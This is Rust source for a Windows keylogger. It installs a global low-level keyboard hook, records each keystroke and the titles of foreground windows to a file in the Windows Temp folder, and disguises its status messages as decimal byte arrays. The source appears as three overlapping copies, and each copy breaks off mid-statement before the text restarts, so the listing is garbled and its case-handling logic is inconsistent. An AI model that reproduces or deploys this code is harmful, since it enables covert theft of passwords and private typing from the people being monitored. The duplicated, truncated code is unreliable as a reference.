use std::fs::OpenOptions;
use std::io::Write;
use std::ptr::null_mut;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT,
    VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE,
    VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT,
    VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1,
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8,
    VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7,
    VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY,
    VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL,
    VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB,
    VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn f1(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let current_window = GetForegroundWindow();
            if current_window != x2 {
                x2 = current_window;
                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                let t = title.trim_end_matches('\0');
                let s: String = [91, 87, 105, 110, 100, 111, 119, 58, 32, 93]
                    .iter()
                    .map(|&x| x as char)
                    .collect();
                log_to_file(&format!("{}{}\n", s, t));
            }

            let key = match p.vkCode as i32 {
                0x41 => {
                    if caps {
                        if x1 {
                            "A"
                        } else {
                            "a"
                        }
                    } else if x1 {
                        "A"
                    } else {
                        "a"
                    }
                }
                0x42 => {
                    if caps {
                        if x1 {
                            "B"
                        } else {
                            "b"
                        }
                    } else if x1 {
                        "B"
                    } else {
                        "b"
                    }
                }
                0x43 => {
                    if caps {
                        if x1 {
                            "c"
                        } else {
                            "C"
                        }
                    } else if x1 {
                        "C"
                    } else {
                        "c"
                    }
                }
                0x44 => {
                    if caps {
                        if x1 {
                            "d"
                        } else {
                            "D"
                        }
                    } else if x1 {
                        "D"
                    } else {
                        "d"
                    }
                }
                0x45 => {
                    if caps {
                        if x1 {
                            "e"
                        } else {
                            "E"
                        }
                    } else if x1 {
                        "E"
                    } else {
                        "e"
                    }
                }
                0x46 => {
                    if caps {
                        if x1 {
                            "f"
                        } else {
                            "F"
                        }
                    } else if x1 {
                        "F"
                    } else {
                        "f"
                    }
                }
                0x47 => {
                    if caps {
                        if x1 {
                            "g"
                        } else {
                            "G"
                        }
                    } else if x1 {
                        "G"
                    } else {
                        "g"
                    }
                }
                0x48 => {
                    if caps {
                        if x1 {
                            "h"
                        } else {
                            "H"
                        }
                    } else if x1 {
                        "H"
                    } else {
                        "h"
                    }
                }
                0x49 => {
                    if caps {
                        if x1 {
                            "i"
                        } else {
                            "I"
                        }
                    } else if x1 {
                        "I"
                    } else {
                        "i"
                    }
                }
                0x4A => {
                    if caps {
                        if x1 {
                            "j"
                        } else {
                            "J"
                        }
                    } else if x1 {
                        "J"
                    } else {
                        "j"
                    }
                }
                0x4B => {
                    if caps {
                        if x1 {
                            "k"
                        } else {
                            "K"
                        }
                    } else if x1 {
                        "K"
                    } else {
                        "k"
                    }
                }
                0x4C => {
                    if caps {
                        if x1 {
                            "l"
                        } else {
                            "L"
                        }
                    } else if x1 {
                        "L"
                    } else {
                        "l"
                    }
                }
                0x4D => {
                    if caps {
                        if x1 {
                            "m"
                        } else {
                            "M"
                        }
                    } else if x1 {
                        "M"
                    } else {
                        "m"
                    }
                }
                0x4E => {
                    if caps {
                        if x1 {
                            "n"
                        } else {
                            "N"
                        }
                    } else if x1 {
                        "N"
                    } else {
                        "n"
                    }
                }
                0x4F => {
                    if caps {
                        if x1 {
                            "o"
                        } else {
                            "O"
                        }
                    } else if x1 {
                        "O"
                    } else {
                        "o"
                    }
                }
                0x50 => {
                    if caps {
                        if x1 {
                            "p"
                        } else {
                            "P"
                        }
                    } else if x1 {
                        "P"
                    } else {
                        "p"
                    }
                }
                0x51 => {
                    if caps {
                        if x1 {
                            "q"
                        } else {
                            "Q"
                        }
                    } else if x1 {
                        "Q"
                    } else {
                        "q"
                    }
                }
                0x52 => {
                    if caps {
                        if x1 {
                            "r"
                        } else {
                            "R"
                        }
                    } else if x1 {
                        "R"
                    } else {
                        "r"
                    }
                }
                0x53 => {
                    if caps {
                        if x1 {
                            "s"
                        } else {
                            "S"
                        }
                    } else if x1 {
                        "S"
                    } else {
                        "s"
                    }
                }
                0x54 => {
                    if caps {
                        if x1 {
                            "t"
                        } else {
                            "T"
                        }
                    } else if x1 {
                        "T"
                    } else {
                        "t"
                    }
                }
                0x55 => {
                    if caps {
                        if x1 {
                            "u"
                        } else {
                            "U"
                        }
                    } else if x1 {
                        "U"
                    } else {
                        "u"
                    }
                }
                0x56 => {
                    if caps {
                        if x1 {
                            "v"
                        } else {
                            "V"
                        }
                    } else if x1 {
                        "V"
                    } else {
                        "v"
                    }
                }
                0x57 => {
                    if caps {
                        if x1 {
                            "w"
                        } else {
                            "W"
                        }
                    } else if x1 {
                        "W"
                    } else {
                        "w"
                    }
                }
                0x58 => {
                    if caps {
                        if x1 {
                            "x"
                        } else {
                            "X"
                        }
                    } else if x1 {
                        "X"
                    } else {
                        "x"
                    }
                }
                0x59 => {
                    if caps {
                        if x1 {
                            "y"
                        } else {
                            "Y"
                        }
                    } else if x1 {
                        "Y"
                    } else {
                        "y"
                    }
                }
                0x5A => {
                    if caps {
                        if x1 {
                            "z"
                        } else {
                            "Z"
                        }
                    } else if x1 {
                        "Z"
                    } else {
                        "z"
                    }
                }
                VK_SLEEP => "[SLEEP]",
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => "[F1]",
                0x71 => "[F2]",
                0x72 => "[F3]",
                0x73 => "[F4]",
                0x74 => "[F5]",
                0x75 => "[F6]",
                0x76 => "[F7]",
                0x77 => "[F8]",
                0x78 => "[F9]",
                0x79 => "[F10]",
                0x7A => "[F11]",
                0x7B => "[F12]",
                0x7C => "[F13]",
                0x7D => "[F14]",
                0x7E => "[F15]",
                0x7F => "[F16]",
                0x80 => "[F17]",
                0x81 => "[F18]",
                0x82 => "[F19]",
                0x83 => "[F20]",
                0x84 => "[F21]",
                0x85 => "[F22]",
                0x86 => "[F23]",
                0x87 => "[F24]",
                VK_NUMLOCK => "[NUM-LOCK]",
                VK_SCROLL => "[SCROLL-LOCK]",
                VK_BACK => "[BACK]",
                VK_TAB => "[TAB]",
                VK_CLEAR => "[CLEAR]",
                VK_RETURN => "[ENTER]",
                VK_SHIFT => "[SHIFT]",
                VK_CONTROL => "[CTRL]",
                VK_MENU => "[ALT]",
                VK_PAUSE => "[PAUSE]",
                VK_CAPITAL => "[CAP-LOCK]",
                VK_ESCAPE => "[ESC]",
                VK_SPACE => "[SPACE]",
                VK_PRIOR => "[PAGEUP]",
                VK_NEXT => "[PAGEDOWN]",
                VK_END => "[END]",
                VK_HOME => "[HOME]",
                VK_LEFT => "[LEFT]",
                VK_UP => "[UP]",
                VK_RIGHT => "[RIGHT]",
                VK_DOWN => "[DOWN]",
                VK_SELECT => "[SELECT]",
                VK_PRINT => "[PRINT]",
                VK_SNAPSHOT => "[PRTSCRN]",
                VK_INSERT => "[INS]",
                VK_DELETE => "[DEL]",
                VK_HELP => "[HELP]",
                0x30 => {
                    if x1 {
                        "!"
                    } else {
                        "1"
                    }
                }
                0x31 => {
                    if x1 {
                        "@"
                    } else {
                        "2"
                    }
                }
                0x32 => {
                    if x1 {
                        "#"
                    } else {
                        "3"
                    }
                }
                0x33 => {
                    if x1 {
                        "$"
                    } else {
                        "4"
                    }
                }
                0x34 => {
                    if x1 {
                        "%"
                    } else {
                        "5"
                    }
                }
                0x35 => {
                    if x1 {
                        "^"
                    } else {
                        "6"
                    }
                }
                0x36 => {
                    if x1 {
                        "&"
                    } else {
                        "7"
                    }
                }
                0x37 => {
                    if x1 {
                        "*"
                    } else {
                        "8"
                    }
                }
                0x38 => {
                    if x1 {
                        "("
                    } else {
                        "9"
                    }
                }
                0x39 => {
                    if x1 {
                        ")"
                    } else {
                        "0"
                    }
                }
                VK_LWIN => "[WIN]",
                VK_RWIN => "[WIN]",
                VK_LSHIFT => "[SHIFT]",
                VK_RSHIFT => "[SHIFT]",
                VK_LCONTROL => "[CTRL]",
                VK_RCONTROL => "[CTRL]",
                VK_OEM_1 => {
                    if x1 {
                        ":"
                    } else {
                        ";"
                    }
                }
                VK_OEM_PLUS => {
                    if x1 {
                        "+"
                    } else {
                        "="
                    }
                }
                VK_OEM_COMMA => {
                    if x1 {
                        "<"
                    } else {
                        ","
                    }
                }
                VK_OEM_MINUS => {
                    if x1 {
                        "_"
                    } else {
                        "-"
                    }
                }
                VK_OEM_PERIOD => {
                    if x1 {
                        ">"
                    } else {
                        "."
                    }
                }
                VK_OEM_2 => {
                    if x1 {
                        "?"
                    } else {
                        "/"
                    }
                }
                VK_OEM_3 => {
                    if x1 {
                        "~"
                    } else {
                        "`"
                    }
                }
                VK_OEM_4 => {
                    if x1 {
                        "{"
                    } else {
                        "["
                    }
                }
                VK_OEM_5 => {
                    if x1 {
                        "\\"
                    } else {
                        "|"
                    }
                }
                VK_OEM_6 => {
                    if x1 {
                        "}"
                    } else {
                        "]"
                    }
                }
                VK_OEM_7 => {
                    if x1 {
                        "\""
                    } else {
                        "'"
                    }
                }
                VK_PLAY => "[PLAY]",
                VK_ZOOM => "[ZOOM]",
                VK_OEM_CLEAR => "[CLEAR]",
                VK_CANCEL => "[CTRL-C]",
                _ => "[UNKNOWN]",
            };

            log_to_file(key);
        }

        if w_param == WM_KEYUP as usize
            && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32)
        {
            x1 = false;
        }
    }

    CallNextHookEx(x3, n_code, w_param, l_param)
}

fn log_to_file(content: &str) {
    if let Ok(mut file) = OpenOptions::new()
        .create(true)
        .append(true)
        .open("C:\\Windows\\Temp\\log.txt")
    {
        writeln!(file, "{}", content).unwrap();
    }
}

unsafe fn f2() {
    UnhookWindowsHookEx(x3);
}

fn main() {
    unsafe {
        let s: String = [91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100]
            .iter()
            .map(|&x| x as char)
            .collect();
        println!("{}", s);

        let h_instance = GetModuleHandleW(null_mut());
        if h_instance.is_null() {
            let s: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101]
                .iter()
                .map(|&x| x as char)
                .collect();
            println!("{}", s);
            return;
        }

        x3 = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(f1),
            h_instance,
            0,
        );

        if x3.is_null() {
            let s: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107]
                .iter()
                .map(|&x| x as char)
                .collect();
            println!("{}", s);
            return;
        }

        let s: String = [91, 42, 93, 32, 75, 101, 121, 
use std::fs::OpenOptions;
use std::io::Write;
use std::ptr::null_mut;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT,
    VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE,
    VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT,
    VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1,
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8,
    VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7,
    VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY,
    VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL,
    VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB,
    VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn f1(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let current_window = GetForegroundWindow();
            if current_window != x2 {
                x2 = current_window;
                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                let t = title.trim_end_matches('\0');
                let s: String = [91, 87, 105, 110, 100, 111, 119, 58, 32, 93]
                    .iter()
                    .map(|&x| x as char)
                    .collect();
                log_to_file(&format!("{}{}\n", s, t));
            }

            let key = match p.vkCode as i32 {
                0x41 => {
                    if caps {
                        if x1 {
                            "A"
                        } else {
                            "a"
                        }
                    } else if x1 {
                        "A"
                    } else {
                        "a"
                    }
                }
                0x42 => {
                    if caps {
                        if x1 {
                            "B"
                        } else {
                            "b"
                        }
                    } else if x1 {
                        "B"
                    } else {
                        "b"
                    }
                }
                0x43 => {
                    if caps {
                        if x1 {
                            "c"
                        } else {
                            "C"
                        }
                    } else if x1 {
                        "C"
                    } else {
                        "c"
                    }
                }
                0x44 => {
                    if caps {
                        if x1 {
                            "d"
                        } else {
                            "D"
                        }
                    } else if x1 {
                        "D"
                    } else {
                        "d"
                    }
                }
                0x45 => {
                    if caps {
                        if x1 {
                            "e"
                        } else {
                            "E"
                        }
                    } else if x1 {
                        "E"
                    } else {
                        "e"
                    }
                }
                0x46 => {
                    if caps {
                        if x1 {
                            "f"
                        } else {
                            "F"
                        }
                    } else if x1 {
                        "F"
                    } else {
                        "f"
                    }
                }
                0x47 => {
                    if caps {
                        if x1 {
                            "g"
                        } else {
                            "G"
                        }
                    } else if x1 {
                        "G"
                    } else {
                        "g"
                    }
                }
                0x48 => {
                    if caps {
                        if x1 {
                            "h"
                        } else {
                            "H"
                        }
                    } else if x1 {
                        "H"
                    } else {
                        "h"
                    }
                }
                0x49 => {
                    if caps {
                        if x1 {
                            "i"
                        } else {
                            "I"
                        }
                    } else if x1 {
                        "I"
                    } else {
                        "i"
                    }
                }
                0x4A => {
                    if caps {
                        if x1 {
                            "j"
                        } else {
                            "J"
                        }
                    } else if x1 {
                        "J"
                    } else {
                        "j"
                    }
                }
                0x4B => {
                    if caps {
                        if x1 {
                            "k"
                        } else {
                            "K"
                        }
                    } else if x1 {
                        "K"
                    } else {
                        "k"
                    }
                }
                0x4C => {
                    if caps {
                        if x1 {
                            "l"
                        } else {
                            "L"
                        }
                    } else if x1 {
                        "L"
                    } else {
                        "l"
                    }
                }
                0x4D => {
                    if caps {
                        if x1 {
                            "m"
                        } else {
                            "M"
                        }
                    } else if x1 {
                        "M"
                    } else {
                        "m"
                    }
                }
                0x4E => {
                    if caps {
                        if x1 {
                            "n"
                        } else {
                            "N"
                        }
                    } else if x1 {
                        "N"
                    } else {
                        "n"
                    }
                }
                0x4F => {
                    if caps {
                        if x1 {
                            "o"
                        } else {
                            "O"
                        }
                    } else if x1 {
                        "O"
                    } else {
                        "o"
                    }
                }
                0x50 => {
                    if caps {
                        if x1 {
                            "p"
                        } else {
                            "P"
                        }
                    } else if x1 {
                        "P"
                    } else {
                        "p"
                    }
                }
                0x51 => {
                    if caps {
                        if x1 {
                            "q"
                        } else {
                            "Q"
                        }
                    } else if x1 {
                        "Q"
                    } else {
                        "q"
                    }
                }
                0x52 => {
                    if caps {
                        if x1 {
                            "r"
                        } else {
                            "R"
                        }
                    } else if x1 {
                        "R"
                    } else {
                        "r"
                    }
                }
                0x53 => {
                    if caps {
                        if x1 {
                            "s"
                        } else {
                            "S"
                        }
                    } else if x1 {
                        "S"
                    } else {
                        "s"
                    }
                }
                0x54 => {
                    if caps {
                        if x1 {
                            "t"
                        } else {
                            "T"
                        }
                    } else if x1 {
                        "T"
                    } else {
                        "t"
                    }
                }
                0x55 => {
                    if caps {
                        if x1 {
                            "u"
                        } else {
                            "U"
                        }
                    } else if x1 {
                        "U"
                    } else {
                        "u"
                    }
                }
                0x56 => {
                    if caps {
                        if x1 {
                            "v"
                        } else {
                            "V"
                        }
                    } else if x1 {
                        "V"
                    } else {
                        "v"
                    }
                }
                0x57 => {
                    if caps {
                        if x1 {
                            "w"
                        } else {
                            "W"
                        }
                    } else if x1 {
                        "W"
                    } else {
                        "w"
                    }
                }
                0x58 => {
                    if caps {
                        if x1 {
                            "x"
                        } else {
                            "X"
                        }
                    } else if x1 {
                        "X"
                    } else {
                        "x"
                    }
                }
                0x59 => {
                    if caps {
                        if x1 {
                            "y"
                        } else {
                            "Y"
                        }
                    } else if x1 {
                        "Y"
                    } else {
                        "y"
                    }
                }
                0x5A => {
                    if caps {
                        if x1 {
                            "z"
                        } else {
                            "Z"
                        }
                    } else if x1 {
                        "Z"
                    } else {
                        "z"
                    }
                }
                VK_SLEEP => "[SLEEP]",
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => "[F1]",
                0x71 => "[F2]",
                0x72 => "[F3]",
                0x73 => "[F4]",
                0x74 => "[F5]",
                0x75 => "[F6]",
                0x76 => "[F7]",
                0x77 => "[F8]",
                0x78 => "[F9]",
                0x79 => "[F10]",
                0x7A => "[F11]",
                0x7B => "[F12]",
                0x7C => "[F13]",
                0x7D => "[F14]",
                0x7E => "[F15]",
                0x7F => "[F16]",
                0x80 => "[F17]",
                0x81 => "[F18]",
                0x82 => "[F19]",
                0x83 => "[F20]",
                0x84 => "[F21]",
                0x85 => "[F22]",
                0x86 => "[F23]",
                0x87 => "[F24]",
                VK_NUMLOCK => "[NUM-LOCK]",
                VK_SCROLL => "[SCROLL-LOCK]",
                VK_BACK => "[BACK]",
                VK_TAB => "[TAB]",
                VK_CLEAR => "[CLEAR]",
                VK_RETURN => "[ENTER]",
                VK_SHIFT => "[SHIFT]",
                VK_CONTROL => "[CTRL]",
                VK_MENU => "[ALT]",
                VK_PAUSE => "[PAUSE]",
                VK_CAPITAL => "[CAP-LOCK]",
                VK_ESCAPE => "[ESC]",
                VK_SPACE => "[SPACE]",
                VK_PRIOR => "[PAGEUP]",
                VK_NEXT => "[PAGEDOWN]",
                VK_END => "[END]",
                VK_HOME => "[HOME]",
                VK_LEFT => "[LEFT]",
                VK_UP => "[UP]",
                VK_RIGHT => "[RIGHT]",
                VK_DOWN => "[DOWN]",
                VK_SELECT => "[SELECT]",
                VK_PRINT => "[PRINT]",
                VK_SNAPSHOT => "[PRTSCRN]",
                VK_INSERT => "[INS]",
                VK_DELETE => "[DEL]",
                VK_HELP => "[HELP]",
                0x30 => {
                    if x1 {
                        "!"
                    } else {
                        "1"
                    }
                }
                0x31 => {
                    if x1 {
                        "@"
                    } else {
                        "2"
                    }
                }
                0x32 => {
                    if x1 {
                        "#"
                    } else {
                        "3"
                    }
                }
                0x33 => {
                    if x1 {
                        "$"
                    } else {
                        "4"
                    }
                }
                0x34 => {
                    if x1 {
                        "%"
                    } else {
                        "5"
                    }
                }
                0x35 => {
                    if x1 {
                        "^"
                    } else {
                        "6"
                    }
                }
                0x36 => {
                    if x1 {
                        "&"
                    } else {
                        "7"
                    }
                }
                0x37 => {
                    if x1 {
                        "*"
                    } else {
                        "8"
                    }
                }
                0x38 => {
                    if x1 {
                        "("
                    } else {
                        "9"
                    }
                }
                0x39 => {
                    if x1 {
                        ")"
                    } else {
                        "0"
                    }
                }
                VK_LWIN => "[WIN]",
                VK_RWIN => "[WIN]",
                VK_LSHIFT => "[SHIFT]",
                VK_RSHIFT => "[SHIFT]",
                VK_LCONTROL => "[CTRL]",
                VK_RCONTROL => "[CTRL]",
                VK_OEM_1 => {
                    if x1 {
                        ":"
                    } else {
                        ";"
                    }
                }
                VK_OEM_PLUS => {
                    if x1 {
                        "+"
                    } else {
                        "="
                    }
                }
                VK_OEM_COMMA => {
                    if x1 {
                        "<"
                    } else {
                        ","
                    }
                }
                VK_OEM_MINUS => {
                    if x1 {
                        "_"
                    } else {
                        "-"
                    }
                }
                VK_OEM_PERIOD => {
                    if x1 {
                        ">"
                    } else {
                        "."
                    }
                }
                VK_OEM_2 => {
                    if x1 {
                        "?"
                    } else {
                        "/"
                    }
                }
                VK_OEM_3 => {
                    if x1 {
                        "~"
                    } else {
                        "`"
                    }
                }
                VK_OEM_4 => {
                    if x1 {
                        "{"
                    } else {
                        "["
                    }
                }
                VK_OEM_5 => {
                    if x1 {
                        "\\"
                    } else {
                        "|"
                    }
                }
                VK_OEM_6 => {
                    if x1 {
                        "}"
                    } else {
                        "]"
                    }
                }
                VK_OEM_7 => {
                    if x1 {
                        "\""
                    } else {
                        "'"
                    }
                }
                VK_PLAY => "[PLAY]",
                VK_ZOOM => "[ZOOM]",
                VK_OEM_CLEAR => "[CLEAR]",
                VK_CANCEL => "[CTRL-C]",
                _ => "[UNKNOWN]",
            };

            log_to_file(key);
        }

        if w_param == WM_KEYUP as usize
            && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32)
        {
            x1 = false;
        }
    }

    CallNextHookEx(x3, n_code, w_param, l_param)
}

fn log_to_file(content: &str) {
    if let Ok(mut file) = OpenOptions::new()
        .create(true)
        .append(true)
        .open("C:\\Windows\\Temp\\log.txt")
    {
        writeln!(file, "{}", content).unwrap();
    }
}

unsafe fn f2() {
    UnhookWindowsHookEx(x3);
}

fn main() {
    unsafe {
        let s: String = [91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100]
            .iter()
            .map(|&x| x as char)
            .collect();
        println!("{}", s);

        let h_instance = GetModuleHandleW(null_mut());
        if h_instance.is_null() {
            let s: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101]
                .iter()
                .map(|&x| x as char)
                .collect();
            println!("{}", s);
            return;
        }

        x3 = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(f1),
            h_instance,
            0,
        );

        if x3.is_null() {
            let s: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107]
                .iter()
                .map(|&x| x as char)
                .collect();
            println!("{}", s);
            return;
        }

        let mut msg: winapi::shared::windef::MSG = std::mem::zeroed();
        while GetMessageW(&mut msg, null_mut(), 
use std::fs::OpenOptions;
use std::io::Write;
use std::ptr::null_mut;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT,
    VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE,
    VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT,
    VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1,
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8,
    VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7,
    VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY,
    VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL,
    VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB,
    VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut x3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn f1(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        if w_param == WM_KEYDOWN as usize || w_param == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let current_window = GetForegroundWindow();
            if current_window != x2 {
                x2 = current_window;
                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                let t = title.trim_end_matches('\0');
                let s: String = [91, 87, 105, 110, 100, 111, 119, 58, 32, 93]
                    .iter()
                    .map(|&x| x as char)
                    .collect();
                log_to_file(&format!("{}{}\n", s, t));
            }

            let key = match p.vkCode as i32 {
                0x41 => {
                    if caps {
                        if x1 {
                            "A"
                        } else {
                            "a"
                        }
                    } else if x1 {
                        "A"
                    } else {
                        "a"
                    }
                }
                0x42 => {
                    if caps {
                        if x1 {
                            "B"
                        } else {
                            "b"
                        }
                    } else if x1 {
                        "B"
                    } else {
                        "b"
                    }
                }
                0x43 => {
                    if caps {
                        if x1 {
                            "c"
                        } else {
                            "C"
                        }
                    } else if x1 {
                        "C"
                    } else {
                        "c"
                    }
                }
                0x44 => {
                    if caps {
                        if x1 {
                            "d"
                        } else {
                            "D"
                        }
                    } else if x1 {
                        "D"
                    } else {
                        "d"
                    }
                }
                0x45 => {
                    if caps {
                        if x1 {
                            "e"
                        } else {
                            "E"
                        }
                    } else if x1 {
                        "E"
                    } else {
                        "e"
                    }
                }
                0x46 => {
                    if caps {
                        if x1 {
                            "f"
                        } else {
                            "F"
                        }
                    } else if x1 {
                        "F"
                    } else {
                        "f"
                    }
                }
                0x47 => {
                    if caps {
                        if x1 {
                            "g"
                        } else {
                            "G"
                        }
                    } else if x1 {
                        "G"
                    } else {
                        "g"
                    }
                }
                0x48 => {
                    if caps {
                        if x1 {
                            "h"
                        } else {
                            "H"
                        }
                    } else if x1 {
                        "H"
                    } else {
                        "h"
                    }
                }
                0x49 => {
                    if caps {
                        if x1 {
                            "i"
                        } else {
                            "I"
                        }
                    } else if x1 {
                        "I"
                    } else {
                        "i"
                    }
                }
                0x4A => {
                    if caps {
